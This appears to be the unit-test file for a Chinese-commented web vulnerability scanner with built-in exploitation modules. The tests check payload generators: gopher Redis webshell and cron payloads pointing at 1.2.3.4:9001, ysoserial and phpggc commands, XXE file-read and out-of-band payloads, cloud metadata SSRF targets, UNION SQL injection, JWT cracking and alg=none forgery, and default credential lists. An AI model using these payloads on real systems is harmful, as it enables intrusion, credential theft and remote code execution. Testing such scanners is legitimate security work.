"""
纯函数单元测试（无需网络）
运行:  cd webscanner && python -m pytest tests/ -v
       或  python tests/test_units.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.http import (extract_forms, extract_links, url_params,
                        strip_query, build_url, parse_cookies)
from core.config import ScanConfig
from core.result import ScanResult


# ---------------- utils.http ----------------
def test_parse_cookies():
    assert parse_cookies("a=1; b=2") == {"a": "1", "b": "2"}
    assert parse_cookies("") == {}
    assert parse_cookies("x=y=z") == {"x": "y=z"}


def test_url_params():
    assert url_params("http://h/p?a=1&b=2") == {"a": "1", "b": "2"}
    assert url_params("http://h/p") == {}
    assert url_params("http://h/p?flag=") == {"flag": ""}


def test_strip_and_build():
    assert strip_query("http://h/p?a=1") == "http://h/p"
    out = build_url("http://h/p?a=1", {"a": "2", "b": "3"})
    assert url_params(out) == {"a": "2", "b": "3"}
    assert out.startswith("http://h/p?")


def test_extract_links_same_host_only():
    html = ('<a href="/a">x</a><a href="http://other.com/b">y</a>'
            '<a href="http://h/c">z</a><a href="javascript:void(0)">j</a>')
    links = extract_links(html, "http://h/")
    assert "http://h/a" in links
    assert "http://h/c" in links
    assert all("other.com" not in l for l in links)
    assert all("javascript" not in l for l in links)


def test_extract_forms():
    html = ('<form method="post" action="/login">'
            '<input name="user" value="admin"><input name="pw"></form>')
    forms = extract_forms(html, "http://h/")
    assert len(forms) == 1
    assert forms[0]["method"] == "POST"
    assert forms[0]["action"] == "http://h/login"
    assert "user" in forms[0]["inputs"] and "pw" in forms[0]["inputs"]


# ---------------- core.config (scope) ----------------
def test_scope_default_locks_host():
    c = ScanConfig(target="http://app.example.com")
    assert c.in_scope("http://app.example.com/x")
    assert not c.in_scope("http://api.example.com/x")   # 子域默认不在范围
    assert not c.in_scope("http://evil.com")


def test_scope_suffix_match():
    c = ScanConfig(target="http://app.example.com", scope=["example.com"])
    assert c.in_scope("http://api.example.com")
    assert c.in_scope("http://example.com")
    assert not c.in_scope("http://evilexample.com")     # 不能被后缀误匹配
    assert not c.in_scope("http://evil.com")


def test_normalized_target():
    assert ScanConfig(target="example.com").normalized_target() == "http://example.com"
    assert ScanConfig(target="https://x").normalized_target() == "https://x"


# ---------------- core.result (dedup + scoring) ----------------
def test_result_dedup():
    r = ScanResult("t")
    assert r.add("XSS", "HIGH", "same", url="u") is True
    assert r.add("XSS", "HIGH", "same", url="u") is False   # 重复被忽略
    assert len(r.findings) == 1


def test_risk_score_and_grade():
    r = ScanResult("t")
    assert r.risk_score() == 0 and r.risk_grade() == "良好"
    r.add("SQL 注入", "CRITICAL", "x")
    r.add("XSS", "HIGH", "y")
    assert r.risk_score() == 25 + 12 == 37
    assert r.risk_grade() == "高危"
    # 同一类别重复叠加被 PER_CATEGORY_CAP 限制，避免单个模块刷爆总分
    for i in range(20):
        r.add("SQL 注入", "CRITICAL", f"重复{i}")
    assert r.risk_score() == 30 + 12
    # 总分封顶 100
    for i in range(10):
        r.add(f"虚构类别{i}", "CRITICAL", f"c{i}")
    assert r.risk_score() == 100
    assert r.risk_grade() == "严重"


def test_summary_counts():
    r = ScanResult("t")
    r.add("a", "HIGH", "1"); r.add("b", "HIGH", "2"); r.add("c", "LOW", "3")
    s = r.summary()
    assert s["HIGH"] == 2 and s["LOW"] == 1 and s["CRITICAL"] == 0


# ---------------- v8: 作用域 ----------------
def test_in_scope_locks_host():
    cfg = ScanConfig(target="http://example.com")
    assert cfg.in_scope("http://example.com/a") is True
    # 默认锁定目标主机本身（不含其子域），但不允许其它主机
    assert cfg.in_scope("http://evil.com") is False
    assert cfg.in_scope("http://example.com.evil.com") is False
    assert cfg.in_scope("http://sub.example.com") is False


def test_in_scope_suffix():
    cfg = ScanConfig(target="http://example.com", scope=["example.com"])
    assert cfg.in_scope("http://sub.example.com") is True
    assert cfg.in_scope("http://example.com") is True
    assert cfg.in_scope("http://notexample.com") is False


# ---------------- v8: 配置文件 ----------------
def test_configfile_parsing(tmp_path=None):
    import tempfile
    from core.configfile import load_config_file
    content = ("[scanner]\nthreads = 20\ntimeout = 5\npassive = true\n"
               "canary = my.oob.test\nskip = subdomain, ports\n")
    p = tempfile.NamedTemporaryFile("w", suffix=".cfg", delete=False, encoding="utf-8")
    p.write(content); p.close()
    cfg = load_config_file(p.name)
    assert cfg["threads"] == 20
    assert cfg["timeout"] == 5.0
    assert cfg["passive"] is True
    assert cfg["canary"] == "my.oob.test"
    assert cfg["skip"] == {"subdomain", "ports"}


# ---------------- v8: JWT 解码 ----------------
def test_jwt_regex_and_decode():
    from modules.jwt_check import JWT_RE, _b64d
    import json
    tok = ("eyJhbGciOiJub25lIn0."
           "eyJ1c2VyIjoiYm9iIiwiaXNfYWRtaW4iOnRydWV9.")
    found = JWT_RE.findall("cookie=" + tok + "; other=1")
    assert tok in found
    header = json.loads(_b64d(tok.split(".")[0]))
    payload = json.loads(_b64d(tok.split(".")[1]))
    assert header["alg"] == "none"
    assert payload["is_admin"] is True


# ---------------- v8: 指纹版本提取 ----------------
def test_fingerprint_version():
    from modules.fingerprint import Fingerprinter
    hdrs = {"x-powered-by": "PHP/7.4.3", "server": "nginx/1.18.0"}
    # PHP 版本来自 x-powered-by，不应被 CMS generator 污染
    assert Fingerprinter._version_for("PHP", "语言", hdrs, "WordPress 5.8") == "7.4.3"
    assert Fingerprinter._version_for("Nginx", "服务器", hdrs, "") == "1.18.0"
    # CMS 才用 generator
    assert Fingerprinter._version_for("WordPress", "CMS", hdrs, "WordPress 5.8") == "5.8"


# ---------------- v9: 模板引擎 ----------------
def test_template_matcher():
    from core.template_engine import TemplateRunner

    class FakeResp:
        def __init__(self, status, text, headers=None):
            self.status_code = status
            self.text = text
            self.headers = headers or {}
    tr = TemplateRunner(None, [])
    # status matcher
    assert tr._match({"type": "status", "status": [200]}, FakeResp(200, "")) is True
    assert tr._match({"type": "status", "status": [200]}, FakeResp(404, "")) is False
    # word matcher (and/or)
    r = FakeResp(200, "hello world foo")
    assert tr._match({"type": "word", "words": ["hello", "foo"],
                      "condition": "and"}, r) is True
    assert tr._match({"type": "word", "words": ["hello", "zzz"],
                      "condition": "and"}, r) is False
    assert tr._match({"type": "word", "words": ["hello", "zzz"],
                      "condition": "or"}, r) is True
    # regex + negative
    assert tr._match({"type": "regex", "regex": ["h.llo"]}, r) is True
    assert tr._match({"type": "regex", "regex": ["zzz"], "negative": True}, r) is True
    # header matcher
    r2 = FakeResp(200, "", {"X-Powered-By": "PHP"})
    assert tr._match({"type": "header", "headers": ["x-powered-by"]}, r2) is True


def test_template_eval_condition():
    from core.template_engine import TemplateRunner

    class FakeResp:
        status_code = 200
        text = "swagger openapi"
        headers = {}
    tr = TemplateRunner(None, [])
    ms = [{"type": "status", "status": [200]},
          {"type": "word", "words": ["swagger"]}]
    assert tr._eval(ms, "and", FakeResp()) is True
    ms2 = [{"type": "status", "status": [500]},
           {"type": "word", "words": ["swagger"]}]
    assert tr._eval(ms2, "and", FakeResp()) is False
    assert tr._eval(ms2, "or", FakeResp()) is True


# ---------------- v9: 敏感路径库 ----------------
def test_exposures_dedup_and_size():
    from core.data.exposures import EXPOSURES
    # 去重：路径唯一
    paths = [p for p, _, _ in EXPOSURES]
    assert len(paths) == len(set(paths))
    # 规模足够（构成 1000+ 检测点的主体之一）
    assert len(EXPOSURES) > 300


# ---------------- v9: SSRF 汇聚点判定 ----------------
def test_ssrf_looks_url():
    from modules.ssrf import _looks_url, SSRF_PARAM_NAMES
    assert _looks_url("http://a.com/x") is True
    assert _looks_url("//evil.com") is True
    assert _looks_url("example.com/path") is True
    assert _looks_url("123") is False
    assert _looks_url("hello") is False
    assert "url" in SSRF_PARAM_NAMES and "id" not in SSRF_PARAM_NAMES


# ---------------- v9: 版本比较 ----------------
def test_cve_version_compare():
    from modules.cve_version import _cmp, _lt
    assert _cmp("1.18.0", "1.21.0") < 0
    assert _cmp("1.21.0", "1.18.0") > 0
    assert _cmp("2.4.51", "2.4.51") == 0
    assert _lt("1.18.0", "1.21.0") is True
    assert _lt("2.0", "1.9") is False


# ---------------- v9: 检测规则总量 ----------------
def test_total_checks_over_1000():
    from core.engine import total_checks
    assert total_checks() > 1000


# ---------------- v10: 反序列化特征识别 ----------------
def test_deserial_detectors():
    import base64
    from modules.deserial import (_java_b64, _php_serialized, _python_pickle,
                                   _ruby_marshal, _dotnet_viewstate)
    # Java 序列化 magic 0xAC 0xED -> base64 "rO0AB"
    assert _java_b64("rO0ABXNyABc") is True
    assert _java_b64("hello") is False
    # PHP 序列化对象/数组
    assert _php_serialized('O:8:"stdClass":1:{s:1:"a";i:1;}') is True
    assert _php_serialized('a:2:{i:0;s:1:"x";}') is True
    assert _php_serialized('{"json":"obj"}') is False   # 不误判 JSON
    assert _php_serialized('hello world') is False
    # Python pickle protocol magic
    assert _python_pickle(base64.b64encode(b"\x80\x04testing").decode()) is True
    assert _python_pickle(base64.b64encode(b"not pickle").decode()) is False
    # Ruby Marshal magic \x04\x08
    assert _ruby_marshal(base64.b64encode(b"\x04\x08abc").decode()) is True
    # .NET ViewState
    assert _dotnet_viewstate("/wEPDwUKLT") is True
    assert _dotnet_viewstate("random") is False


# ---------------- v10: SSI 命中计数 ----------------
def test_ssi_hits():
    from modules.ssi import _hits
    body = "DOCUMENT_ROOT=/var/www SERVER_SOFTWARE=nginx REQUEST_METHOD=GET"
    signs = ["DOCUMENT_ROOT", "SERVER_SOFTWARE", "REQUEST_METHOD", "GATEWAY_INTERFACE"]
    assert _hits(body, signs) == 3   # 需 >=2 才判定，此处 3
    assert _hits("just a colon: and year 2024", signs) == 0   # 不再被冒号/年份误判


# ---------------- v10: 注入模块签名齐备 ----------------
def test_injection_modules_loaded():
    from modules.nosqli import ERROR_SIGNS, BOOL_PAIRS
    from modules.ldap_xpath import LDAP_ERRORS, XPATH_ERRORS
    from modules.prototype import ELInjectionScanner
    assert len(ERROR_SIGNS) >= 5 and len(BOOL_PAIRS) >= 2
    assert len(LDAP_ERRORS) >= 5 and len(XPATH_ERRORS) >= 5
    # EL 载荷含算术标记以便判定求值
    assert any(exp == "49" for _, exp in ELInjectionScanner.PAYLOADS)


# ---------------- v10: CSP 绕过域库 ----------------
def test_csp_bypass_hosts():
    from modules.csp import BYPASS_HOSTS
    assert "ajax.googleapis.com" in BYPASS_HOSTS
    assert len(BYPASS_HOSTS) >= 5


# ---------------- v10: 检测规则总量（扩容后） ----------------
def test_total_checks_v10():
    from core.engine import total_checks, PLAN
    assert total_checks() > 1300
    assert len(PLAN) >= 50


# ---------------- v11: 软 404 相似度过滤 ----------------
def test_soft404_similarity():
    from core.scanner import BaseScanner, ScanContext
    from core.config import ScanConfig
    from core.result import ScanResult

    class FakeResp:
        def __init__(self, status, text):
            self.status_code = status
            self.text = text
            self.headers = {}
    cfg = ScanConfig(target="http://x")
    ctx = ScanContext(cfg, ScanResult("http://x"))
    # 手动注入软 404 校准样本
    ctx.soft404 = {"statuses": {200},
                   "samples": ["<html><body>Page not found. Sorry!</body></html>"]}
    s = BaseScanner(ctx)
    # 与样本几乎一致 -> 判为软 404
    assert s.is_soft404(FakeResp(200, "<html><body>Page not found. Sorry!</body></html>")) is True
    # 完全不同的真实内容 -> 不是软 404
    assert s.is_soft404(FakeResp(200, "<html><h1>Admin Panel</h1><form>login</form></html>")) is False
    # 状态码不匹配 -> 不是软 404
    assert s.is_soft404(FakeResp(404, "whatever")) is False


# ---------------- v11: DOM XSS 源/汇 ----------------
def test_domxss_sources_sinks():
    from modules.dom_xss import SOURCES, SINKS
    # SOURCES 是正则字符串（点被转义为 \.），按子串判断关键字
    assert any("location" in s and "hash" in s for s in SOURCES)
    labels = [lbl for _, lbl in SINKS]
    assert "innerHTML" in labels and "eval" in labels
    assert len(SINKS) >= 6


# ---------------- v11: PHP 包装器 base64 判定 ----------------
def test_phpwrapper_base64():
    import base64
    from modules.phpwrappers import PHPWrapperScanner
    # 较长的 PHP 源码，base64 后超过阈值且含源码特征
    php = b"<?php echo 'hello world'; function login($u){ return true; } $x=1; ?>"
    src = base64.b64encode(php).decode()
    blob = "junk prefix " + src + " suffix junk"
    assert PHPWrapperScanner._looks_base64_blob(blob) is True
    # 普通短 base64 不含源码特征 -> 不判定
    assert PHPWrapperScanner._looks_base64_blob(base64.b64encode(b"hi").decode()) is False


# ---------------- v11: 安全头策略检查项 ----------------
def test_header_policy_checks():
    from modules.header_policy import CHECKS
    keys = [k for k, *_ in CHECKS]
    assert "referrer-policy" in keys
    assert "cross-origin-opener-policy" in keys


# ---------------- v11: 请求预算配置 ----------------
def test_max_requests_config():
    from core.config import ScanConfig
    cfg = ScanConfig(target="http://x", max_requests=500)
    assert cfg.max_requests == 500
    assert ScanConfig(target="http://x").max_requests == 0   # 默认不限制


# ---------------- v11: 检测规则总量（再扩容） ----------------
def test_total_checks_v11():
    from core.engine import total_checks, PLAN
    assert total_checks() > 1500
    assert len(PLAN) >= 60


# ---------------- v12: PoC DSL 匹配器 ---------------- 
def test_poc_dsl_eval():
    from core.poc_engine import dsl_match
    fields = {"status_code": 200, "body": "hello world abc",
              "all_headers": "Server: Nginx", "content_length": 100}
    assert dsl_match("status_code == 200", fields) is True
    assert dsl_match("status_code != 404", fields) is True
    assert dsl_match("len(body) > 5 && contains(body, 'world')", fields) is True
    assert dsl_match("contains(body, 'zzz')", fields) is False
    assert dsl_match("body =~ 'h.llo'", fields) is True
    assert dsl_match("body !~ 'zzz'", fields) is True
    assert dsl_match("contains(to_lower(all_headers), 'server: nginx')", fields) is True
    assert dsl_match("content_length >= 100 && status_code <= 200", fields) is True
    # 未知函数/语法错误不应抛异常，返回 False
    assert dsl_match("evil_func(body) == 1", fields) is False
    assert dsl_match("body ===", fields) is False


def test_poc_helpers():
    from core.poc_engine import _resolve_helpers, _hexdec, _b64
    assert _resolve_helpers("{{BaseURL}}/api", {"BaseURL": "http://h"}) == "http://h/api"
    assert _resolve_helpers("x{{base64('a')}}", {}) == "xYQ=="
    assert _resolve_helpers("{{hex_decode('4142')}}", {}) == "AB"
    assert len(_resolve_helpers("{{randstr(6)}}", {})) == 6
    assert _resolve_helpers("no placeholders", {}) == "no placeholders"
    assert _b64("a") == "YQ=="
    assert _hexdec("4142") == "AB"


def test_poc_path_list_normalization():
    from core.poc_engine import PocRunner

    class FakeScanner:
        target = "http://127.0.0.1:1"
        def url(self, p):
            return f"{self.target}/{p.lstrip('/')}"
    runner = PocRunner(FakeScanner(), [])
    # path 既可以是字符串，也可以是列表
    req = {"method": "GET", "path": ["/a", "/b"]}
    out = runner._build_request(req, {})
    assert len(out) == 2
    assert out[0][1] == "http://127.0.0.1:1/a"
    assert out[1][1] == "http://127.0.0.1:1/b"
    req2 = {"method": "GET", "path": "/single"}
    out2 = runner._build_request(req2, {})
    assert len(out2) == 1 and out2[0][1] == "http://127.0.0.1:1/single"
    req3 = {"method": "GET", "paths": ["/x", "/y"]}
    out3 = runner._build_request(req3, {})
    assert [u for _, u, _, _ in out3] == ["http://127.0.0.1:1/x", "http://127.0.0.1:1/y"]


def test_poc_payload_cap():
    from core.poc_engine import PocRunner

    class FakeScanner:
        target = "http://127.0.0.1:1"
        def url(self, p):
            return f"{self.target}/{p.lstrip('/')}"
    runner = PocRunner(FakeScanner(), [])
    req = {"attack": "clusterbomb",
           "payloads": {"a": [str(i) for i in range(100)],
                        "b": [str(i) for i in range(100)]}}
    combos = runner._payload_combos(req)
    assert len(combos) <= runner.MAX_PAYLOAD_COMBOS
    assert len(combos) == 500   # 100x100 被截断到 500


def test_poc_json_extract():
    from core.poc_engine import _json_get
    data = {"data": {"users": [{"name": "admin"}]}}
    assert _json_get(data, "data.users[0].name") == "admin"
    assert _json_get(data, "data.missing") is None


def test_poc_library_size():
    from modules.poc import load_library, poc_stats
    tpls = load_library()
    stats = poc_stats(tpls)
    assert stats["total"] >= 1000        # 1000+ PoC 模板
    assert stats["runnable"] >= 1000
    sev = stats["severity"]
    assert sev.get("critical", 0) > 100  # 高危/严重级覆盖面


def test_poc_library_no_duplicate_ids():
    from modules.poc import load_library
    tpls = load_library()
    ids = [t.get("id") for t in tpls]
    assert len(ids) == len(set(ids))   # 自定义目录与内置库去重


def test_list_pocs_tag_filter():
    import contextlib, io
    from modules.poc import list_pocs
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        tpls = list_pocs(tag="thinkphp")
    assert tpls
    from modules.poc import _tag_list
    assert all("thinkphp" in _tag_list(t.get("info") or {}) for t in tpls)


def test_poc_only_plan():
    from core.config import ScanConfig
    from core.engine import build_plan, PoCScanner
    cfg = ScanConfig(target="http://x", poc_only=True)
    plan = build_plan(cfg)
    assert len(plan) == 1 and plan[0] is PoCScanner


def test_poc_only_overrides_passive():
    from core.config import ScanConfig
    from core.engine import build_plan, PoCScanner
    # --poc-only 与 --passive 同时给出时，PoC 仍应执行（显式意图优先）
    cfg = ScanConfig(target="http://x", poc_only=True, passive=True)
    plan = build_plan(cfg)
    assert plan == [PoCScanner]


def test_total_checks_v12():
    from core.engine import total_checks, PLAN
    assert total_checks() > 9000          # v12: PoC 库 8600+ 使总量破万
    assert len(PLAN) >= 62


# ---------------- v12.1: 版本 / canary / 模板支持 / 去重 ----------------
def test_version_source_of_truth():
    import os
    import re
    from core.version import __version__, __tool_version__
    assert re.fullmatch(r"\d+\.\d+\.\d+", __version__)
    assert __tool_version__ == f"WebVulnScanner v{__version__}"
    path = os.path.join(os.path.dirname(__file__), "..", "pyproject.toml")
    with open(path, encoding="utf-8") as f:
        text = f.read()
    assert re.search(r'^version\s*=\s*"%s"' % re.escape(__version__), text, re.M)


def test_canary_usable():
    from core.version import canary_usable, DEFAULT_CANARY
    assert canary_usable("abc.oast.me") is True
    assert canary_usable(DEFAULT_CANARY) is False      # 默认占位符
    assert canary_usable("") is False
    assert canary_usable("x.example.com") is False     # RFC 2606 保留域


def test_template_supported():
    from core.poc_engine import template_supported
    assert template_supported({"requests": [{"method": "GET", "path": ["/"]}]}) is True
    assert template_supported({"requests": [{"raw": ["GET / HTTP/1.1"]}]}) is True
    assert template_supported({"requests": [{"method": "GET", "race": True}]}) is False
    assert template_supported({"requests": [{"method": "TRACE"}]}) is False
    assert template_supported({"code": [{"engine": ["python"]}]}) is False


def test_tag_dedup_keeps_higher_severity():
    r = ScanResult("t")
    assert r.add("安全头缺失", "LOW", "缺 X", tag="hdr:x-frame-options") is True
    assert r.add("安全头缺失", "MEDIUM", "缺 X（更准）", tag="hdr:x-frame-options") is True
    assert r.add("安全头缺失", "LOW", "缺 X（噪音）", tag="hdr:x-frame-options") is False
    assert len(r.findings) == 2


def test_info_category_discount():
    r = ScanResult("t")
    for i in range(50):
        r.add("安全头缺失", "LOW", f"h{i}")
    assert r.risk_score() < 50          # 配置类打折，不会把目标抬成高危


def test_set_cookie_list_parse():
    from utils.http import parse_set_cookie
    name, value, attrs = parse_set_cookie(
        "sid=abc123; Path=/; Expires=Wed, 21 Oct 2026 07:28:00 GMT; HttpOnly")
    assert name == "sid" and value == "abc123"
    assert attrs["path"] == "/" and "httponly" in attrs
    assert "secure" not in attrs


# ---------------- v12.2 利用级能力 ----------------

def test_jwt_sign_verify_and_crack():
    from modules.jwt_check import sign_hs, verify_hs, forge_none, crack_hs
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"sub": "1", "role": "user"}
    tok = sign_hs(header, payload, "secret")
    assert tok.count(".") == 2
    assert verify_hs(tok, "secret") is True
    assert verify_hs(tok, "wrong") is False
    # 内置字典里就有 "secret"，应能爆破出来
    secret, alg = crack_hs(tok)
    assert secret == "secret" and alg == "HS256"
    # alg=none 伪造：签名段为空
    forged = forge_none(header, payload)
    import base64, json
    head = json.loads(base64.urlsafe_b64decode(forged.split(".")[0] + "=="))
    assert head["alg"] == "none" and forged.endswith(".")


def test_payload_generators():
    from modules.payloads import (generate, gopher_redis_webshell,
                                  gopher_redis_cron, java_cmd, php_cmd)
    assert "ysoserial.jar" in java_cmd("id", "CommonsCollections5")
    assert "phpggc" in php_cmd("id")
    g = gopher_redis_webshell("10.0.0.5", 6379, "/var/www/html/s.php")
    assert g.startswith("gopher://10.0.0.5:6379/_") and "%0d%0a" in g
    assert "CONFIG" in g and "dbfilename" in g
    cron = gopher_redis_cron("127.0.0.1", 6379, "1.2.3.4", 9001)
    assert "/var/spool/cron/" in cron and "1.2.3.4" in cron
    assert generate("python", "id")                 # base64 pickle
    try:
        generate("nope", "id")
        raise AssertionError("未知类型应抛 ValueError")
    except ValueError:
        pass


def test_xxe_payload_builders():
    from modules.xxe import build_file_payload, build_oob_payload, build_error_payload
    p = build_file_payload("file:///etc/passwd")
    assert "<!ENTITY xxe SYSTEM" in p and "file:///etc/passwd" in p
    oob = build_oob_payload("abc.example")
    assert "% remote SYSTEM" in oob and "http://abc.example" in oob
    assert "%file;" in build_error_payload("file:///etc/passwd")


def test_ssrf_metadata_table():
    from modules.ssrf import METADATA_TARGETS, REDIS_GOPHER
    urls = " ".join(t[1] for t in METADATA_TARGETS)
    assert "169.254.169.254" in urls
    assert "metadata.google.internal" in urls
    assert "100.100.100.200" in urls          # 阿里云
    assert "metadata.tencentyun.com" in urls  # 腾讯云
    assert "file:///etc/passwd" in urls
    assert REDIS_GOPHER.startswith("gopher://")


def test_sqli_union_payload_and_lfi_cmd():
    from modules.sqli import SQLiScanner
    p = SQLiScanner._union_payload("1", ["NULL", "concat(0x7c,version())"])
    assert p == "1' UNION SELECT NULL,concat(0x7c,version())-- -"
    from modules.lfi import build_cmd_payloads, build_marked_command
    assert any("id" in x for x in build_cmd_payloads("id"))
    marked = build_marked_command("id")
    payload, start, end = marked[0]
    assert start in payload and end in payload and "id" in payload


def test_upload_form_and_candidates():
    from modules.upload import UploadScanner
    html = ('<form action="/api/up" method="post">'
            '<input type="text" name="title">'
            '<input type="file" name="avatar"></form>')
    field, extra = UploadScanner._file_field(html)
    assert field == "avatar" and extra == {"title": "wvs"}
    names = [v[0] for v in
             __import__("modules.upload", fromlist=["VARIANTS"]).VARIANTS]
    assert "wvs.php" in names and ".htaccess" in names


def test_exploit_config_defaults():
    cfg = ScanConfig("http://x")
    assert cfg.exploit is True                  # v12.2 默认开启利用级
    assert cfg.exploit_cmd == "id"
    assert cfg.upload_probe_only is False
    assert cfg.dump_limit == 20


# ---------------- v13: 服务级利用 / 攻击链 / 战利品 / 原始请求 ----------------
def test_resp_encoder():
    from modules.redis_exploit import RedisClient
    assert RedisClient.encode("PING") == b"*1\r\n$4\r\nPING\r\n"
    assert RedisClient.encode("SET", "k", "v") == (
        b"*3\r\n$3\r\nSET\r\n$1\r\nk\r\n$1\r\nv\r\n")


def test_mysql_lenenc_parser():
    from modules.mysql_exploit import MySQLClient
    assert MySQLClient._lenenc_int(b"\xfb", 0) == (None, 1)
    assert MySQLClient._lenenc_int(b"\x05", 0) == (5, 1)
    assert MySQLClient._lenenc_int(b"\xfc\x01\x01", 0) == (257, 3)


def test_war_builder_is_zip():
    from modules.tomcat_exploit import build_war
    data = build_war("<%--x--%>")
    assert data[:2] == b"PK"
    assert b"WEB-INF/web.xml" in data


def test_raw_request_parse():
    from core.rawrequest import load_raw_request
    import os
    import tempfile
    raw = ("GET /a/b?x=1 HTTP/1.1\r\nHost: t.example\r\n"
           "Cookie: a=1; b=2\r\nX-Test: y\r\n\r\n")
    p = os.path.join(tempfile.gettempdir(), "_wvs_raw_test.txt")
    with open(p, "w", encoding="utf-8", newline="") as f:
        f.write(raw)
    d = load_raw_request(p, "https")
    assert d["target"] == "https://t.example/a/b?x=1"
    assert d["cookies"] == {"a": "1", "b": "2"}
    assert "host" not in {k.lower() for k in d["headers"]}   # Host 用于拼 target
    assert d["headers"].get("x-test") == "y"
    os.remove(p)


def test_session_store_dedup():
    from core.store import SessionStore
    s = SessionStore()
    assert s.add_cred("1.1.1.1", "redis", "", "") is True
    assert s.add_cred("1.1.1.1", "redis", "", "") is False
    assert s.count()["creds"] == 1
    assert "凭据" in s.summary_line()
    assert s.to_dict()["counts"]["creds"] == 1


def test_chain_builder():
    from core.result import ScanResult
    from core.chains import build_chains
    r = ScanResult("http://t.example")
    r.add("SQL注入", "CRITICAL", "报错注入", url="http://t.example/x?id=1")
    r.add("Redis 未授权", "CRITICAL", "Redis 未授权访问", url="1.1.1.1:6379")
    names = [c["name"] for c in build_chains(r)]
    assert any("数据提取" in n for n in names)
    assert all(c["steps"] for c in build_chains(r))


def test_add_chain_dedup():
    from core.result import ScanResult
    r = ScanResult("http://t.example")
    assert r.add_chain("链A", "HIGH", ["a", "b"]) is True
    assert r.add_chain("链A", "HIGH", ["a", "b"]) is False
    assert len(r.chains) == 1


def test_new_modules_exported():
    import modules
    from core.engine import PLAN
    for name in ("RedisExploitScanner", "MySQLExploitScanner", "TomcatExploitScanner",
                 "ActiveMQExploitScanner", "JolokiaExploitScanner", "NacosExploitScanner",
                 "SolrExploitScanner", "ElasticsearchExploitScanner", "LogPoisonScanner"):
        assert hasattr(modules, name), name
    assert len(PLAN) >= 70


def test_default_ports_and_creds():
    from modules.redis_exploit import DEFAULT_PORTS
    from modules.mysql_exploit import DEFAULT_USERS, DEFAULT_PASSWORDS
    from modules.tomcat_exploit import CREDS
    from modules.nacos_exploit import DEFAULT_CREDS
    assert 6379 in DEFAULT_PORTS
    assert "root" in DEFAULT_USERS and len(DEFAULT_PASSWORDS) >= 10
    assert any(u == "tomcat" for u, _ in CREDS)
    assert any(u == "nacos" for u, _ in DEFAULT_CREDS)


if __name__ == "__main__":
    # 允许不装 pytest 也能跑
    fns = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    passed = 0
    for fn in fns:
        try:
            fn(); passed += 1
            print(f"  PASS  {fn.__name__}")
        except AssertionError as e:
            print(f"  FAIL  {fn.__name__}: {e}")
    print(f"\n{passed}/{len(fns)} 通过")
    sys.exit(0 if passed == len(fns) else 1)
